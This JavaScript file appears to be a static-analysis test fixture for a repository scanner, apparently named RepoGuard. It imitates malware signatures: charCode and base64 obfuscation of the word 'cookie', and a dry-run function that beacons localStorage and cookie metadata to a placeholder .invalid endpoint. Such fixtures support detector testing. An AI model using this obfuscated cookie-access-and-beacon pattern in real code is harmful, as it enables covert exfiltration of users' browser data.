// Harmless static-analysis fixture for browser storage access, charCode obfuscation, and beacon patterns.
// Never executed; uses non-resolvable .invalid domain.

// RG-MAL-016: String.fromCharCode + atob obfuscated identifier construction
function decodeCookieProperty() {
  const prop = String.fromCharCode(99, 111, 111, 107, 105, 101); // "cookie"
  const encodedLabel = "UmVwb0d1YXJk"; // "RepoGuard"
  const decodedLabel = typeof atob === "function" ? atob(encodedLabel) : Buffer.from(encodedLabel, "base64").toString("utf8");
  return { prop, decodedLabel };
}

// RG-MAL-017: Suspicious browser storage/cookie access paired with sendBeacon to .invalid endpoint
function mockBrowserTelemetry(send = false) {
  const endpoint = "https://beacon.example.invalid/collect";
  if (send && typeof navigator !== "undefined" && typeof document !== "undefined") {
    const sample = { keys: Object.keys(localStorage || {}).length, hasCookie: Boolean(document.cookie) };
    navigator.sendBeacon(endpoint, JSON.stringify(sample));
  }
  return { dryRun: true, endpoint };
}

module.exports = { decodeCookieProperty, mockBrowserTelemetry };
